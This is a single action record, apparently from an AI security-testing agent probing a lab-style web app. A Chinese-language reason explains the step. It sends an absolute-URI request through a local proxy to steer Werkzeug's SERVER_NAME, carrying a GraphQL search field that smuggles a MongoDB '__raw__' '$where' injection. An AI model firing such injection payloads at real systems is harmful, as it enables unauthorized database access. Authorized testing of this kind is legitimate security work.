# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用代理连接 + 绝对 URI 报文，使 Werkzeug 的 SERVER_NAME 变为 heytheregotrythis.com（而非仅 Host 头），再用 $where 抛错观察库名是否按域切换","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"packet":"POST http://heytheregotrythis.com/api/users HTTP/1.1\r\nHost: heytheregotrythis.com\r\nContent-Type: application/json\r\nContent-Length: 123\r\n\r\n{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10},"identifier":"absolute_uri_servername_probe"}
```

